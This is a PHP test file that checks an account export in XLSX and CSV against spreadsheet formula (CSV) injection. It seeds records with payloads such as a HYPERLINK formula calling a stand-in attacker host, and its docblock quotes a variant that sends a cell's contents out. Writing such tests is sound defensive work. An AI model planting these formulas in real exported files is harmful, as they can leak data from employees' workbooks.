<?php

declare(strict_types=1);

namespace Tests\Feature\Accounts;

use App\Models\User;
use App\Modules\Accounts\Models\Classification;
use App\Modules\Accounts\Models\DistributionPlace;
use App\Modules\Accounts\Models\Entity;
use App\Modules\Accounts\Models\StarlinkAccount;
use App\Modules\Accounts\Services\AccountExportService;
use App\Platform\Auth\Services\PlatformPermissionService;
use App\Platform\Console\GrantExplicitPermissionCommand;
use Illuminate\Foundation\Testing\RefreshDatabase;
use PhpOffice\PhpSpreadsheet\Cell\DataType;
use PhpOffice\PhpSpreadsheet\IOFactory;
use PhpOffice\PhpSpreadsheet\Worksheet\Worksheet;
use Tests\TestCase;
use ZipArchive;

/**
 * An exported account must never become an executable formula.
 *
 * Every value in the file is operator-entered or CSV-imported text. A cell
 * whose text starts with `=`, `+`, `-` or `@` is a formula to Excel,
 * LibreOffice and Sheets, so an account name of
 * `=HYPERLINK("http://attacker/"&A1,"invoice")` becomes a live link in the
 * workbook an employee opens — the classic CSV-injection delivery path, with
 * the export as the vehicle.
 *
 * The export previously wrote every column except `account_number` with
 * `setValue()`, which lets PhpSpreadsheet's value binder decide — and its
 * decision for a leading `=` is "formula".
 *
 * The XLSX assertions reopen the produced workbook with PhpSpreadsheet and
 * inspect the real stored cell type, rather than trusting the writer, and read
 * the stored sheet itself for a formula element. The export writes text as
 * inline strings, which PhpSpreadsheet reads back as type `inlineStr`.
 */
final class AccountExportFormulaSafetyTest extends TestCase
{
    use RefreshDatabase;

    /** One payload per formula trigger, placed in a different column each time. */
    private const HYPERLINK = '=HYPERLINK("http://attacker.test","invoice")';

    private const PLUS = '+SUM(A1:A9)';

    private const MINUS = '-1+1';

    private const AT = '@SUM(A1)';

    private const HARMLESS = 'SN-ORDINARY-1';

    private DistributionPlace $place;

    protected function setUp(): void
    {
        parent::setUp();

        // The classification name reaches the file too, so it gets a payload.
        $classification = Classification::create(['name' => '=DANGEROUS_CLASSIFICATION']);
        $entity = new Entity;
        $entity->forceFill(['classification_id' => $classification->id, 'name' => 'المدير محمد'])->save();
        $this->place = new DistributionPlace;
        $this->place->forceFill(['entity_id' => $entity->id, 'name' => 'مدرسة الزهور'])->save();

        $account = StarlinkAccount::createWithNumber(['account_number' => '0500']);
        $account->forceFill([
            'device_type' => 'standard',
            'classification_id' => $classification->id,
            'entity_id' => $entity->id,
            'distribution_place_id' => $this->place->id,
            'account_name' => self::HYPERLINK,
            'notes' => self::PLUS,
            'ownership_type' => self::MINUS,
            'type' => self::AT,
            'serial_number' => self::HARMLESS,
        ])->save();
    }

    // ---- XLSX ---------------------------------------------------------------

    public function test_no_xlsx_cell_is_stored_as_a_formula(): void
    {
        $sheet = $this->exportedSheet('xlsx');

        foreach ($sheet->getRowIterator(2) as $row) {
            foreach ($row->getCellIterator() as $cell) {
                $this->assertNotSame(
                    DataType::TYPE_FORMULA,
                    $cell->getDataType(),
                    "Cell {$cell->getCoordinate()} was stored as a formula.",
                );
                $this->assertFalse($cell->isFormula(), "Cell {$cell->getCoordinate()} is a formula.");
            }
        }

        // And in the file as stored, whatever a reader makes of it: no cell
        // carries a formula element, while the payloads are there as text.
        $path = $this->exportPath('xlsx');
        $zip = new ZipArchive;
        $this->assertTrue($zip->open($path) === true);
        $stored = (string) $zip->getFromName('xl/worksheets/sheet1.xml');
        $zip->close();
        @unlink($path);
        $this->assertDoesNotMatchRegularExpression('/<f[\s>\/]/', $stored);
        $this->assertStringContainsString(htmlspecialchars(self::HYPERLINK, ENT_XML1 | ENT_QUOTES), $stored);
    }

    public function test_every_dangerous_xlsx_value_is_a_literal_string_with_its_content_intact(): void
    {
        $row = $this->exportedRow('xlsx');
        $sheet = $this->exportedSheet('xlsx');
        $header = $this->exportedRow('xlsx', 1);

        foreach ([
            'اسم الحساب' => self::HYPERLINK,
            'ملاحظات' => self::PLUS,
            'نوع الملكية' => self::MINUS,
            'النوع' => self::AT,
            'التصنيف' => '=DANGEROUS_CLASSIFICATION',
        ] as $column => $expected) {
            $index = array_search($column, $header, true);
            $this->assertIsInt($index, "Column [{$column}] is missing from the export.");

            $coordinate = $sheet->getCell([$index + 1, 2])->getCoordinate();
            $cell = $sheet->getCell($coordinate);

            $this->assertSame(DataType::TYPE_INLINE, $cell->getDataType(), "{$column} is not a string cell.");
            // XLSX carries a type, so nothing has to be added to the value.
            $this->assertSame($expected, $cell->getValueString(), "{$column} content was altered.");
            $this->assertSame($expected, $row[$index], "{$column} does not read back intact.");
        }
    }

    public function test_ordinary_strings_are_untouched(): void
    {
        $header = $this->exportedRow('xlsx', 1);
        $row = $this->exportedRow('xlsx');

        $index = array_search('السيريال', $header, true);
        $this->assertSame(self::HARMLESS, $row[$index]);
        $this->assertStringNotContainsString("'", (string) $row[$index]);
    }

    public function test_a_numeric_looking_account_number_keeps_its_leading_zeros(): void
    {
        $sheet = $this->exportedSheet('xlsx');
        $cell = $sheet->getCell('A2');

        $this->assertSame(DataType::TYPE_INLINE, $cell->getDataType());
        $this->assertSame('0500', $cell->getValueString());
    }

    // ---- CSV ----------------------------------------------------------------

    public function test_dangerous_csv_values_are_neutralised_and_harmless_ones_are_not(): void
    {
        // Parsed, not grepped: the CSV writer doubles inner quotes, so a raw
        // substring search would compare against a differently escaped string
        // and say nothing about what a spreadsheet actually reads.
        $values = $this->csvValues();

        foreach ([self::HYPERLINK, self::PLUS, self::MINUS, self::AT, '=DANGEROUS_CLASSIFICATION'] as $payload) {
            $this->assertContains("'".$payload, $values, "[{$payload}] was written without a guard.");
            $this->assertNotContains($payload, $values, "[{$payload}] also appears unguarded.");
        }

        $this->assertContains(self::HARMLESS, $values);
        $this->assertNotContains("'".self::HARMLESS, $values, 'An ordinary value must not be altered.');
    }

    public function test_the_csv_value_is_still_recognisable_after_neutralisation(): void
    {
        // The guard is one leading apostrophe and nothing else — the payload
        // itself must survive verbatim so a human reading the file sees what
        // was in the database.
        $values = $this->csvValues();
        $guarded = array_values(array_filter($values, fn (string $v): bool => str_starts_with($v, "'")));

        $this->assertCount(5, $guarded, 'Exactly the five dangerous cells are guarded.');
        foreach ($guarded as $value) {
            // One guard character, and the original value verbatim behind it.
            $this->assertFalse(str_starts_with(substr($value, 1), "'"), 'Only one guard character.');
        }
        $this->assertContains("'".self::HYPERLINK, $guarded);
        $this->assertSame(self::HYPERLINK, substr("'".self::HYPERLINK, 1), 'The payload survives verbatim.');
    }

    public function test_the_csv_account_number_keeps_its_leading_zeros(): void
    {
        $this->assertContains('0500', $this->csvValues());
    }

    // ---- the writer itself --------------------------------------------------

    public function test_the_safe_writer_covers_every_exported_column(): void
    {
        // A column added to the export without going through the writer would
        // show up here as an unguarded formula.
        $sheet = $this->exportedSheet('xlsx');
        $header = $this->exportedRow('xlsx', 1);

        $this->assertGreaterThan(15, count($header), 'The export should carry the full column set.');
        foreach (array_keys($header) as $index) {
            $cell = $sheet->getCell([$index + 1, 2]);
            $this->assertNotSame(DataType::TYPE_FORMULA, $cell->getDataType());
        }
    }

    // ---- helpers ------------------------------------------------------------

    /**
     * The data row of the CSV, parsed into values.
     *
     * @return list<string>
     */
    private function csvValues(): array
    {
        $lines = preg_split("/\r\n|\n/", trim($this->exportedFile('csv'))) ?: [];
        $this->assertArrayHasKey(1, $lines, 'The export should have a data row.');

        return array_map(
            fn ($value): string => (string) $value,
            str_getcsv($lines[1], ',', '"', '\\'),
        );
    }

    private function exportedFile(string $format): string
    {
        $path = $this->exportPath($format);
        $contents = (string) file_get_contents($path);
        @unlink($path);

        return $contents;
    }

    private function exportedSheet(string $format): Worksheet
    {
        $path = $this->exportPath($format);
        $sheet = IOFactory::load($path)->getActiveSheet();
        @unlink($path);

        return $sheet;
    }

    /** @return array<int,mixed> */
    private function exportedRow(string $format, int $row = 2): array
    {
        $path = $this->exportPath($format);
        $rows = IOFactory::load($path)->getActiveSheet()->toArray();
        @unlink($path);

        return $rows[$row - 1];
    }

    private function exportPath(string $format): string
    {
        $user = User::factory()->create(['role' => User::ROLE_ADMIN, 'is_admin' => true]);
        app(PlatformPermissionService::class)->bootstrapGrant(
            $user,
            PlatformPermissionService::ACCOUNTS_EXPORT,
            new GrantExplicitPermissionCommand,
        );

        return app(AccountExportService::class)
            ->export($user->fresh(), StarlinkAccount::query(), $format)['path'];
    }
}
